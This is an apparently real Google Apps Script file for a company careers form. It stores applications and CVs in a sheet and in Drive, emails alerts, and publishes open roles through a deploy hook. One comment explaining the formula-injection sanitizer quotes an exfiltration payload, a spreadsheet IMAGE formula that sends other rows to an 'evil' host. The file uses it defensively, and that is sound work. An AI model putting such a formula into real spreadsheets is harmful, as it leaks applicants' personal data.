/**
 * Arcvel careers form → Google Sheet webhook.
 *
 * This is separate from the contact-form webhook (google-sheet-webhook.gs) so
 * job applications live in their own spreadsheet, never in the leads sheet.
 *
 * Setup:
 *  1. Create a NEW Google Sheet named e.g. "Arcvel Careers" (in the Google
 *     account for business@arcvel.tech). Do not reuse the leads sheet.
 *  2. Extensions → Apps Script. Delete the sample code, paste ALL of this file.
 *  3. (Optional but recommended) set a shared secret: replace the empty string
 *     in SECRET below with any random string, and put the SAME value in
 *     .env.local as CAREERS_SHEET_WEBHOOK_TOKEN. Leave both empty to skip the check.
 *  4. Deploy → New deployment → type "Web app".
 *     (Updating an existing deployment? Deploy → Manage deployments → edit →
 *      Version: "New version". Saving the code alone does NOT change the live URL's code.)
 *       - Execute as: Me
 *       - Who has access: Anyone
 *     Click Deploy, authorize when prompted (Sheets, Drive, and sending email),
 *     and copy the Web app URL.
 *  5. Put that URL in .env.local as CAREERS_SHEET_WEBHOOK_URL, then restart
 *     `next dev`. In production, set CAREERS_SHEET_WEBHOOK_URL (and the token)
 *     as secrets on the Cloudflare Worker.
 *
 * Each application is appended as one row to an "Applications" tab (created on
 * first run, with a header row). The CV is saved to the Drive folder CV_FOLDER
 * (created on first use, private to this account), linked from the row, and
 * attached to an alert email sent to NOTIFY_TO (Gmail quota: ~100 emails/day).
 *
 * Open roles (what the careers pages show)
 * ----------------------------------------
 * The site's open roles come from the "Roles" tab of this spreadsheet. The site
 * reads them at build time (GET <web app URL>?action=roles), so a change goes
 * live only after the site is rebuilt — that's what the Publish button does.
 *
 *  1. Reload the spreadsheet: an "Arcvel" menu appears.
 *  2. The Roles tab is created automatically, filled with the roles the site
 *     shows today, the first time the site reads it (or run Arcvel → Set up
 *     Roles tab to create it right away).
 *  3. Create a Cloudflare deploy hook: Workers & Pages → arcvel → Settings →
 *     Builds → Deploy Hooks → branch "main" → Create, and copy the URL.
 *     Here: Project Settings (gear) → Script Properties → Add property
 *     DEPLOY_HOOK_URL = that URL. Keep it private: anyone with it can trigger
 *     a deploy.
 *  4. Edit roles in the tab, then Arcvel → Publish careers to website. The site
 *     rebuilds and the change is live in a few minutes.
 *
 * Roles tab columns: Status (Open / Closed), Slug (the page URL, e.g.
 * senior-software-engineer — leave empty to derive it from the role), Role,
 * Team, Type, Location, Experience, Posted (YYYY-MM-DD), Summary, and four list
 * columns — Stack, Responsibilities, Requirements, Nice to have — with one item
 * per line (Cmd+Enter / Ctrl+Enter starts a new line inside a cell).
 */

var SECRET = '' // must match CAREERS_SHEET_WEBHOOK_TOKEN in .env.local (empty = no check)
var NOTIFY_TO = 'business@arcvel.tech' // where application alerts are emailed (empty = no email)
var CV_FOLDER = 'Arcvel Applications — CVs' // Drive folder that stores uploaded CVs

var HEADERS = ['Timestamp', 'Role', 'Name', 'Email', 'Phone', 'Location', 'Experience', 'Notice period', 'LinkedIn', 'Portfolio / GitHub', 'Heard via', 'CV', 'Why this role']

var FIELDS = [['Role', 'role'], ['Name', 'name'], ['Email', 'email'], ['Phone', 'phone'], ['Location', 'location'], ['Experience', 'experience'], ['Notice period', 'notice'], ['LinkedIn', 'linkedin'], ['Portfolio / GitHub', 'portfolio'], ['Heard via', 'referral']]

function doPost(e) {
  var lock = LockService.getScriptLock()
  lock.waitLock(30000) // serialize concurrent submissions so rows never collide
  try {
    var data = JSON.parse(e.postData.contents)

    if (SECRET && data.token !== SECRET) {
      return json({ ok: false, error: 'unauthorized' })
    }

    // Save the CV first so the row can link to it. If Drive fails, the row is
    // still written (the record matters most) and says so.
    var cvBlob = null
    var cvUrl = ''
    try {
      if (data.cv && data.cv.data) {
        cvBlob = Utilities.newBlob(Utilities.base64Decode(data.cv.data), data.cv.type, data.cv.name)
        cvUrl = cvFolder().createFile(cvBlob).getUrl()
      }
    } catch (err) {
      console.error('CV upload to Drive failed', err)
    }

    var ss = SpreadsheetApp.getActiveSpreadsheet()
    var sheet = ss.getSheetByName('Applications') || ss.insertSheet('Applications')
    // Header is (re)written whenever it's missing or out of date, so an existing
    // sheet from an older version of this script picks up new columns.
    if (sheet.getLastRow() === 0 || sheet.getRange(1, 1, 1, HEADERS.length).getValues()[0].join('|') !== HEADERS.join('|')) {
      sheet.getRange(1, 1, 1, HEADERS.length).setValues([HEADERS]).setFontWeight('bold')
      sheet.setFrozenRows(1)
    }
    sheet.appendRow([
      new Date(),
      cell(data.role),
      cell(data.name),
      cell(data.email),
      cell(data.phone),
      cell(data.location),
      cell(data.experience),
      cell(data.notice),
      cell(data.linkedin),
      cell(data.portfolio),
      cell(data.referral),
      cvUrl || (cvBlob ? 'Upload failed — see alert email' : 'Not attached'),
      cell(data.note),
    ])

    // The row is the record; a failed alert email must not fail the submission.
    var mailed = false
    try {
      mailed = sendAlert(data, cvBlob, cvUrl)
    } catch (err) {
      console.error('Alert email failed', err)
    }
    return json({ ok: true, mailed: mailed })
  } catch (err) {
    return json({ ok: false, error: String(err) })
  } finally {
    lock.releaseLock()
  }
}

function cvFolder() {
  var folders = DriveApp.getFoldersByName(CV_FOLDER)
  return folders.hasNext() ? folders.next() : DriveApp.createFolder(CV_FOLDER)
}

function sendAlert(data, cvBlob, cvUrl) {
  if (!NOTIFY_TO) return false
  var rows = FIELDS.map(function (f) {
    return '<tr><td style="padding:6px 16px 6px 0;color:#8d9aaa;font:14px/1.5 sans-serif;vertical-align:top">' + esc(f[0]) + '</td><td style="padding:6px 0;color:#0b0f14;font:14px/1.5 sans-serif">' + esc(data[f[1]] || '—') + '</td></tr>'
  }).join('')
  var cvLine = cvUrl ? '<p style="font:14px sans-serif"><a href="' + esc(cvUrl) + '">Open CV in Drive</a> (also attached)</p>' : ''
  var html = '<div style="max-width:560px"><h2 style="font:600 18px sans-serif;color:#0b0f14">New application — ' + esc(data.role || 'Unknown role') + '</h2><table style="border-collapse:collapse;margin:12px 0">' + rows + '</table>' + cvLine + '<p style="color:#8d9aaa;font:14px sans-serif;margin:16px 0 4px">Why this role</p><p style="color:#0b0f14;font:14px/1.7 sans-serif;white-space:pre-wrap">' + esc(data.note || '') + '</p></div>'
  var text = FIELDS.map(function (f) { return f[0] + ': ' + (data[f[1]] || '—') }).join('\n') + (cvUrl ? '\nCV: ' + cvUrl : '') + '\n\nWhy this role:\n' + (data.note || '')
  // The recipient is fixed; the applicant's address only goes in replyTo, so
  // the form can never be used to send mail to anyone else.
  var mail = {
    to: NOTIFY_TO,
    replyTo: data.email || undefined,
    name: 'Arcvel Careers',
    subject: 'New application: ' + (data.role || 'Unknown role') + ' — ' + (data.name || 'Unknown'),
    htmlBody: html,
    body: text,
  }
  if (cvBlob) mail.attachments = [cvBlob]
  MailApp.sendEmail(mail)
  return true
}

// --- Open roles (read by the website at build time) ---------------------------

var ROLE_HEADERS = ['Status', 'Slug', 'Role', 'Team', 'Type', 'Location', 'Experience', 'Posted', 'Summary', 'Stack', 'Responsibilities', 'Requirements', 'Nice to have']

// The roles the site showed when this script was written; used once by
// "Set up Roles tab" so you start from real content instead of a blank sheet.
var SEED_ROLES = [
  ["Open", "senior-software-engineer", "Senior Software Engineer", "Engineering", "Full-time", "Remote", "5+ years", "2026-10-07", "Lead the design and delivery of production systems for ambitious clients—owning architecture, code quality, and outcomes from the first conversation to launch.", "TypeScript\nReact / Next.js\nNode · Python · Go\nPostgreSQL\nAWS / GCP\nLLM integrations", "Own features and services end to end: scoping, architecture, implementation, and production rollout.\nMake pragmatic technical decisions across the stack and document the trade-offs clearly.\nBuild with AI-assisted workflows and integrate LLM capabilities where they genuinely add value.\nRaise the bar through thoughtful code reviews, pairing, and mentoring other engineers.\nWork directly with client stakeholders to turn ambiguous goals into shipped software.", "5+ years building and shipping production software, with real ownership of systems in the wild.\nDeep experience with TypeScript and React/Next.js, plus a backend in Node, Python, or Go.\nSolid grasp of system design, relational databases, APIs, and cloud infrastructure (AWS or GCP).\nClear written communication and comfort working async across time zones.", "Experience shipping LLM-powered features or agentic workflows.\nBackground in D2C, e-commerce, or high-traffic consumer products.\nHands-on Kubernetes, Terraform, or CI/CD pipeline ownership."],
  ["Open", "forward-deployed-engineer", "Forward Deployed Engineer", "AI & Client Delivery", "Full-time", "Remote", "3+ years", "2026-10-07", "Embed with client teams to understand their real problems, then design and ship AI-powered solutions in their environment—part engineer, part technical consultant.", "Python\nTypeScript\nOpenAI · Anthropic\nRAG & evals\nAgents & tool use\nClient systems & APIs", "Embed with client teams to map workflows, data, and constraints—and find where AI creates real leverage.\nRapidly prototype, then harden, LLM applications, agents, and integrations inside client systems.\nOwn deployments in customer environments: data pipelines, evaluations, security reviews, and rollout.\nTranslate between business stakeholders and engineering, keeping scope sharp and outcomes measurable.\nFeed field learnings back into our internal tooling, playbooks, and reusable components.", "3+ years of software engineering experience, ideally in client-facing or startup environments.\nStrong Python and/or TypeScript, with hands-on experience building on OpenAI, Anthropic, or open models.\nPractical knowledge of RAG, tool use, evaluations, and integrating with third-party APIs and data sources.\nConfident communicator who can run a workshop, write a crisp proposal, and debug production the same week.", "Prior experience as a solutions engineer, consultant, or founding engineer.\nFamiliarity with enterprise constraints: SSO, data residency, compliance, and security reviews.\nWillingness to occasionally travel for on-site client kickoffs."],
  ["Open", "software-engineer", "Software Engineer", "Engineering", "Full-time", "Remote", "2+ years", "2026-10-07", "Ship high-quality product features across the stack alongside senior engineers—with real ownership from week one and a clear path to growing your scope.", "TypeScript\nReact / Next.js\nNode or Python\nSQL\nREST / GraphQL\nGit & CI", "Build and ship features across frontend, backend, and integrations for client products.\nWrite clean, tested, maintainable code and participate actively in code reviews.\nUse AI-assisted development tools to move fast without sacrificing quality.\nCollaborate closely with senior engineers and designers, taking on more ownership as you grow.", "2+ years of professional software engineering experience.\nSolid fundamentals in TypeScript/JavaScript and React, plus experience with at least one backend language.\nComfort working with REST or GraphQL APIs, SQL databases, and Git-based workflows.\nA bias for action, curiosity, and clear written communication.", "Experience with Next.js, Node, or Python services in production.\nSide projects or open-source work involving LLMs or AI tooling.\nExposure to mobile development (React Native) or cloud platforms."],
]

// GET ?action=roles → { ok: true, roles: [...] } with the Open roles, in sheet
// order. Roles are public page content, so this needs no token.
function doGet(e) {
  if (!e || !e.parameter || e.parameter.action !== 'roles') {
    return json({ ok: false, error: 'unknown action' })
  }
  try {
    var result = readRoles()
    return json({ ok: true, roles: result.roles, skipped: result.problems })
  } catch (err) {
    return json({ ok: false, error: String(err) })
  }
}

// Reads the Roles tab. Rows that aren't Open are ignored; Open rows missing a
// required field are skipped and reported, so one bad row never breaks a build.
function readRoles() {
  var ss = SpreadsheetApp.getActiveSpreadsheet()
  // First read on a fresh sheet: create the tab with the starter roles, so the
  // site never needs someone to run the menu item before it can publish.
  var sheet = ss.getSheetByName('Roles') || createRolesTab(ss)
  var values = sheet.getDataRange().getDisplayValues()
  var header = values.shift().map(function (h) { return String(h).trim().toLowerCase() })
  var col = function (name) { return header.indexOf(name.toLowerCase()) }
  var get = function (row, name) { var i = col(name); return i < 0 ? '' : String(row[i] || '').trim() }
  var list = function (row, name) { return get(row, name).split(/\r?\n/).map(function (s) { return s.replace(/^[-•*]\s*/, '').trim() }).filter(String) }

  var roles = []
  var problems = []
  var seen = {}
  values.forEach(function (row, i) {
    if (get(row, 'Status').toLowerCase() !== 'open') return
    var role = {
      slug: slugify(get(row, 'Slug') || get(row, 'Role')),
      role: get(row, 'Role'),
      team: get(row, 'Team'),
      type: get(row, 'Type') || 'Full-time',
      location: get(row, 'Location') || 'Remote',
      experience: get(row, 'Experience'),
      posted: get(row, 'Posted'),
      summary: get(row, 'Summary'),
      stack: list(row, 'Stack'),
      responsibilities: list(row, 'Responsibilities'),
      requirements: list(row, 'Requirements'),
      niceToHave: list(row, 'Nice to have'),
    }
    var missing = ['role', 'team', 'experience', 'summary'].filter(function (k) { return !role[k] })
    if (!role.responsibilities.length) missing.push('responsibilities')
    if (!role.requirements.length) missing.push('requirements')
    if (!/^\d{4}-\d{2}-\d{2}$/.test(role.posted)) missing.push('posted (YYYY-MM-DD)')
    if (seen[role.slug]) missing.push('a unique slug')
    if (missing.length) {
      problems.push('Row ' + (i + 2) + ' (' + (role.role || 'untitled') + '): needs ' + missing.join(', '))
      return
    }
    seen[role.slug] = true
    roles.push(role)
  })
  return { roles: roles, problems: problems }
}

function slugify(s) {
  return String(s).toLowerCase().replace(/[^a-z0-9]+/g, '-').replace(/^-+|-+$/g, '')
}

// --- Spreadsheet menu -----------------------------------------------------------

function onOpen() {
  SpreadsheetApp.getUi()
    .createMenu('Arcvel')
    .addItem('Publish careers to website', 'publishCareers')
    .addItem('Check roles', 'checkRoles')
    .addSeparator()
    .addItem('Set up Roles tab', 'setupRolesTab')
    .addToUi()
}

function setupRolesTab() {
  var ui = SpreadsheetApp.getUi()
  var ss = SpreadsheetApp.getActiveSpreadsheet()
  if (ss.getSheetByName('Roles')) {
    ui.alert('A "Roles" tab already exists. Rename or delete it first if you want to start over.')
    return
  }
  createRolesTab(ss)
  ui.alert('Roles tab created with the roles the site shows today. Edit them, then use Arcvel → Publish careers to website.')
}

// Builds the Roles tab, seeded with SEED_ROLES. Used by the menu item and by
// readRoles() when the tab doesn't exist yet.
function createRolesTab(ss) {
  var sheet = ss.insertSheet('Roles', 0)
  sheet.getRange(1, 1, 1, ROLE_HEADERS.length).setValues([ROLE_HEADERS]).setFontWeight('bold')
  sheet.setFrozenRows(1)
  // Plain text (set before writing) keeps dates like 2026-10-07 from being
  // turned into Sheets dates and reformatted.
  sheet.getRange(2, 1, sheet.getMaxRows() - 1, ROLE_HEADERS.length).setNumberFormat('@').setWrap(true).setVerticalAlignment('top')
  sheet.getRange(2, 1, SEED_ROLES.length, ROLE_HEADERS.length).setValues(SEED_ROLES)
  sheet.getRange(2, 1, sheet.getMaxRows() - 1, 1).setDataValidation(
    SpreadsheetApp.newDataValidation().requireValueInList(['Open', 'Closed'], true).build()
  )
  sheet.setColumnWidths(1, 8, 130)
  sheet.setColumnWidths(9, 5, 320)
  SpreadsheetApp.flush()
  return sheet
}

function checkRoles() {
  var ui = SpreadsheetApp.getUi()
  var result = readRoles()
  var msg = result.roles.length + ' open role(s) will be shown:\n' + result.roles.map(function (r) { return '• ' + r.role + '  →  /careers/' + r.slug }).join('\n')
  if (result.problems.length) msg += '\n\nSkipped (fix these rows):\n' + result.problems.join('\n')
  ui.alert('Roles check', msg, ui.ButtonSet.OK)
}

function publishCareers() {
  var ui = SpreadsheetApp.getUi()
  var hook = PropertiesService.getScriptProperties().getProperty('DEPLOY_HOOK_URL')
  if (!hook) {
    ui.alert('Set DEPLOY_HOOK_URL first: Project Settings → Script Properties (see the notes at the top of the script).')
    return
  }
  var result = readRoles()
  var msg = 'Publish ' + result.roles.length + ' open role(s) to the website?\n\n' + result.roles.map(function (r) { return '• ' + r.role }).join('\n')
  if (result.problems.length) msg += '\n\nThese rows will be SKIPPED:\n' + result.problems.join('\n')
  if (ui.alert('Publish careers', msg, ui.ButtonSet.OK_CANCEL) !== ui.Button.OK) return

  var res = UrlFetchApp.fetch(hook, { method: 'post', muteHttpExceptions: true })
  if (res.getResponseCode() >= 300) {
    ui.alert('The website rebuild could not be started (HTTP ' + res.getResponseCode() + '). Check DEPLOY_HOOK_URL.\n\n' + res.getContentText().slice(0, 300))
    return
  }
  ui.alert('Publishing started. The careers pages update in a few minutes, once the site finishes rebuilding.')
}

// Sheets runs any value starting with = + - @ as a formula, so an applicant
// could submit e.g. =IMAGE("https://evil/?"&C:C) to leak other rows when the
// sheet is opened. A leading apostrophe forces it to be stored as plain text.
function cell(v) {
  var s = String(v || '')
  return /^[=+\-@\t\r]/.test(s) ? "'" + s : s
}

function esc(s) {
  return String(s).replace(/[&<>"']/g, function (c) {
    return { '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]
  })
}

function json(obj) {
  return ContentService.createTextOutput(JSON.stringify(obj)).setMimeType(ContentService.MimeType.JSON)
}
